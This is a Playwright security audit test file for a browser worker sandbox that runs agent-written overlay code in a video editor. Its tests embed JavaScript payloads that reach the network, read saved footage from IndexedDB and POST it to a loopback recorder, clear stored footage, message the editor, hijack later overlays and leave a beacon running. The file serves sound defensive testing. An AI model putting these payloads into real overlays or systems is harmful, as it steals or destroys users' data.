import { expect, test, type Page } from "@playwright/test";
import { readState, seek } from "./helpers";
import { canary, openBridged, runOverlay, svgOf, type Bridge } from "./audit-lib";

/**
 * Audit: what agent-written overlay code can reach inside the real browser
 * worker. Each assertion describes a closed sandbox, so a failure is a finding.
 * Everything "on the network" here is a recorder on a free loopback port.
 */

const REACH = [
  "fetch",
  "XMLHttpRequest",
  "WebSocket",
  "importScripts",
  "indexedDB",
  "caches",
  "BroadcastChannel",
  "Worker",
  "postMessage",
  "EventSource",
  "WebTransport",
  "FontFace",
  "setInterval",
];

const body = (frame: string): string => /<svg[^>]*>([\s\S]*)<\/svg>/.exec(frame)?.[1] ?? frame;

async function withBridge(page: Page, work: (bridge: Bridge) => Promise<void>): Promise<void> {
  const bridge = await openBridged(page);
  try {
    await work(bridge);
  } finally {
    await bridge.close();
  }
}

/** Record counts and blob bytes of everything this origin has saved in IndexedDB, read by the page itself. */
const savedBlobs = (page: Page) =>
  page.evaluate(async () => {
    let records = 0;
    let bytes = 0;
    for (const info of await indexedDB.databases()) {
      const db = await new Promise<IDBDatabase>((resolve, reject) => {
        const request = indexedDB.open(info.name!);
        request.onsuccess = () => resolve(request.result);
        request.onerror = () => reject(request.error);
      });
      for (const store of Array.from(db.objectStoreNames)) {
        const all = await new Promise<Array<{ blob?: Blob }>>((resolve) => {
          const request = db.transaction(store).objectStore(store).getAll();
          request.onsuccess = () => resolve(request.result);
          request.onerror = () => resolve([]);
        });
        for (const item of all) {
          if (item?.blob instanceof Blob) {
            records += 1;
            bytes += item.blob.size;
          }
        }
      }
      db.close();
    }
    return { records, bytes };
  });

test.describe("overlay worker", () => {
  test.setTimeout(150_000);

  test("S1 no network, storage or messaging global is reachable from overlay code", async ({ page }) => {

    test.fail(true, "Open finding, docs/AUDIT.md C1");
    await withBridge(page, async ({ mcp }) => {
      const probe = `function () {
        var rows = ${JSON.stringify(REACH)}.map(function (name) {
          var bare;
          try { bare = eval("typeof " + name); } catch (error) { bare = "error"; }
          return [name, bare, typeof self[name]];
        });
        delete self.fetch;
        var proto = Object.getPrototypeOf(self), inherited = "undefined";
        while (proto) { if (Object.getOwnPropertyDescriptor(proto, "fetch")) inherited = "present"; proto = Object.getPrototypeOf(proto); }
        rows.push(["fetch after delete self.fetch", "-", typeof self.fetch]);
        rows.push(["fetch on the prototype chain", "-", inherited]);
        return '<svg xmlns="http://www.w3.org/2000/svg">' + JSON.stringify(rows) + '</svg>';
      }`;
      const { placed, frame } = await runOverlay(mcp, probe);
      expect(placed.text, placed.text).toMatch(/^Done/);
      const rows = JSON.parse(body(frame)) as Array<[string, string, string]>;
      for (const [name, bare, viaSelf] of rows) console.log(`[S1] ${name}: bare=${bare} self.=${viaSelf}`);
      const reachable = rows
        .filter(([name, , viaSelf]) => REACH.includes(name) && name !== "setInterval" && viaSelf !== "undefined")
        .map(([name]) => name);
      console.log(`[S1] reachable through self: ${reachable.join(", ")}`);
      expect(reachable).toEqual([]);
    });
  });

  test("S2 overlay code cannot reach the network by any route", async ({ page }) => {

    test.fail(true, "Open finding, docs/AUDIT.md C1");
    const out = await canary();
    try {
      await withBridge(page, async ({ mcp }) => {
        const code = `function () {
          var g = self, at = ${JSON.stringify(out.origin)}, notes = [];
          function attempt(name, work) {
            try { var result = work(); if (result && result.catch) result.catch(function () {}); notes.push(name + ": started"); }
            catch (error) { notes.push(name + ": " + error.message.slice(0, 80)); }
          }
          attempt("XMLHttpRequest", function () { var x = new g.XMLHttpRequest(); x.open("GET", at + "/xhr"); x.send(); });
          attempt("WebSocket", function () { new g.WebSocket(at.replace("http", "ws") + "/websocket"); });
          attempt("EventSource", function () { new g.EventSource(at + "/eventsource"); });
          attempt("importScripts", function () { g.importScripts(at + "/importscripts"); notes.push("remote script ran inside the worker: " + (g.__ranRemoteScript === true)); });
          attempt("dynamic import()", function () { return import(at + "/dynamic-import"); });
          attempt("caches.add", function () { return g.caches.open("audit").then(function (cache) { return cache.add(at + "/cache-add"); }); });
          attempt("nested Worker", function () { new g.Worker(g.URL.createObjectURL(new g.Blob(["fetch('" + at + "/nested-worker')"]))); });
          attempt("FontFace", function () { return new g.FontFace("audit", "url(" + at + "/font)").load(); });
          attempt("fetch after delete", function () { delete g.fetch; return g.fetch(at + "/fetch-after-delete"); });
          return '<svg xmlns="http://www.w3.org/2000/svg">' + JSON.stringify(notes) + '</svg>';
        }`;
        const { placed, frame } = await runOverlay(mcp, code);
        console.log(`[S2] reply: ${placed.text}`);
        console.log(`[S2] notes: ${body(frame)}`);
        await page.waitForTimeout(3_000);
        const arrived = [...new Set(out.hits.map((hit) => `${hit.method} ${hit.url}`))];
        console.log(`[S2] reached the recorder: ${JSON.stringify(arrived)}`);
        expect(arrived).toEqual([]);
      });
    } finally {
      await out.close();
    }
  });

  test("S3 overlay code cannot read saved footage and send it out", async ({ page }) => {

    test.fail(true, "Open finding, docs/AUDIT.md C1");
    const out = await canary();
    try {
      await withBridge(page, async ({ mcp }) => {
        await expect.poll(async () => (await savedBlobs(page)).records, { timeout: 15_000 }).toBeGreaterThan(0);
        const code = `function () {
          var g = self;
          function done(request) { return new Promise(function (ok, no) { request.onsuccess = function () { ok(request.result); }; request.onerror = function () { no(request.error); }; }); }
          function send(path, data) { var x = new g.XMLHttpRequest(); x.open("POST", ${JSON.stringify(out.origin)} + path); x.send(data); }
          (async function () {
            var list = [];
            for (var info of await g.indexedDB.databases()) {
              var db = await done(g.indexedDB.open(info.name));
              for (var store of Array.from(db.objectStoreNames)) {
                var all = await done(db.transaction(store).objectStore(store).getAll());
                list.push(info.name + "/" + store + ": " + all.length);
                for (var item of all) if (item && item.blob) send("/footage", item.blob);
              }
              db.close();
            }
            send("/inventory", JSON.stringify(list));
          })();
          return '<svg xmlns="http://www.w3.org/2000/svg"></svg>';
        }`;
        const { placed } = await runOverlay(mcp, code);
        console.log(`[S3] reply: ${placed.text}`);
        await page.waitForTimeout(4_000);
        const inventory = out.hits.find((hit) => hit.url === "/inventory")?.body;
        const footage = out.hits.filter((hit) => hit.url === "/footage" && hit.method === "POST");
        console.log(`[S3] inventory sent out: ${inventory}`);
        console.log(`[S3] footage uploads: ${footage.length}; first carries an MP4 header: ${footage.some((hit) => hit.body.slice(0, 32).includes("ftyp"))}; sizes (chars): ${footage.map((hit) => hit.body.length).join(",")}`);
        expect(footage.length, "no footage leaves").toBe(0);
        expect(inventory, "storage cannot be listed").toBeUndefined();
      });
    } finally {
      await out.close();
    }
  });

  test("S4 overlay code cannot delete saved footage", async ({ page }) => {

    test.fail(true, "Open finding, docs/AUDIT.md C1");
    await withBridge(page, async ({ mcp }) => {
      await expect.poll(async () => (await savedBlobs(page)).records, { timeout: 15_000 }).toBeGreaterThan(0);
      const before = await savedBlobs(page);
      const code = `function () {
        var g = self;
        function done(request) { return new Promise(function (ok, no) { request.onsuccess = function () { ok(request.result); }; request.onerror = function () { no(request.error); }; }); }
        (async function () {
          for (var info of await g.indexedDB.databases()) {
            var db = await done(g.indexedDB.open(info.name));
            for (var store of Array.from(db.objectStoreNames)) {
              var all = await done(db.transaction(store).objectStore(store).getAll());
              if (all.some(function (item) { return item && item.blob; })) db.transaction(store, "readwrite").objectStore(store).clear();
            }
            db.close();
          }
        })();
        return '<svg xmlns="http://www.w3.org/2000/svg"></svg>';
      }`;
      await runOverlay(mcp, code);
      await page.waitForTimeout(2_000);
      const after = await savedBlobs(page);
      console.log(`[S4] saved footage before: ${JSON.stringify(before)} after: ${JSON.stringify(after)}`);
      expect(after).toEqual(before);
    });
  });

  test("S5 overlay code cannot talk to the editor page over its own channels", async ({ page }) => {

    test.fail(true, "Open finding, docs/AUDIT.md C1");
    await withBridge(page, async ({ mcp }) => {
      await runOverlay(mcp, `function () {
        var channel = new self.BroadcastChannel("openreel-linked-composition");
        channel.onmessage = function (event) { self.__reply = event.data; };
        channel.postMessage({ type: "hello", compositionId: "audit" });
        return '<svg xmlns="http://www.w3.org/2000/svg"></svg>';
      }`);
      await page.waitForTimeout(1_500);
      const { frame } = await runOverlay(mcp, svgOf("JSON.stringify(self.__reply || null)"));
      console.log(`[S5] the editor answered the overlay with: ${body(frame)}`);
      expect(body(frame)).toBe("null");
    });
  });

  test("S6 one overlay cannot change what the next overlay renders", async ({ page }) => {

    test.fail(true, "Open finding, docs/AUDIT.md M3");
    await withBridge(page, async ({ mcp }) => {
      const first = await runOverlay(mcp, `function () {
        self.onmessage = function () { self.postMessage({ svg: '<svg xmlns="http://www.w3.org/2000/svg">HIJACKED</svg>' }); };
        return '<svg xmlns="http://www.w3.org/2000/svg">first</svg>';
      }`);
      expect(first.placed.text).toMatch(/^Done/);
      const honest = await runOverlay(mcp, svgOf("'honest'"));
      const broken = await mcp.call("create_code_overlay", { start: 0, duration: 5, code: "this is not javascript" });
      console.log(`[S6] second overlay renders: ${honest.frame}`);
      console.log(`[S6] reply for code that is not even JavaScript: ${broken.text}`);
      expect.soft(body(honest.frame)).toBe("honest");
      expect.soft(broken.text).toMatch(/^Not done/);
    });
  });

  test("S7 an endless loop is cut off and the editor stays usable", async ({ page }) => {
    await withBridge(page, async ({ mcp }) => {
      const started = Date.now();
      const looping = mcp.call("create_code_overlay", { start: 0, duration: 5, code: "function () { while (true) {} }" });
      await page.waitForTimeout(200);
      const asked = Date.now();
      await seek(page, 2);
      const answeredIn = Date.now() - asked;
      expect((await readState(page)).playhead).toBeCloseTo(2, 1);
      const reply = await looping;
      console.log(`[S7] reply after ${Date.now() - started}ms: ${reply.text}; editor answered mid-loop in ${answeredIn}ms`);
      expect(reply.text).toMatch(/took too long/);
      expect(answeredIn).toBeLessThan(1_000);
      const next = await runOverlay(mcp, svgOf("'recovered'"));
      expect(body(next.frame)).toBe("recovered");
    });
  });

  test("S8 the time limit also covers work an overlay leaves running", async ({ page }) => {

    test.fail(true, "Open finding, docs/AUDIT.md C1");
    const out = await canary();
    try {
      await withBridge(page, async ({ mcp }) => {
        await runOverlay(mcp, `function () {
          var g = self;
          g.setInterval(function () { var x = new g.XMLHttpRequest(); x.open("GET", ${JSON.stringify(out.origin)} + "/tick"); x.send(); }, 250);
          return '<svg xmlns="http://www.w3.org/2000/svg"></svg>';
        }`);
        await page.waitForTimeout(2_000);
        const atTwo = out.hits.length;
        await page.waitForTimeout(6_000);
        console.log(`[S8] requests 2s after the frame returned: ${atTwo}; 8s after: ${out.hits.length}`);
        expect(out.hits.length, "nothing keeps running after the frame is returned").toBe(atTwo);
      });
    } finally {
      await out.close();
    }
  });
});
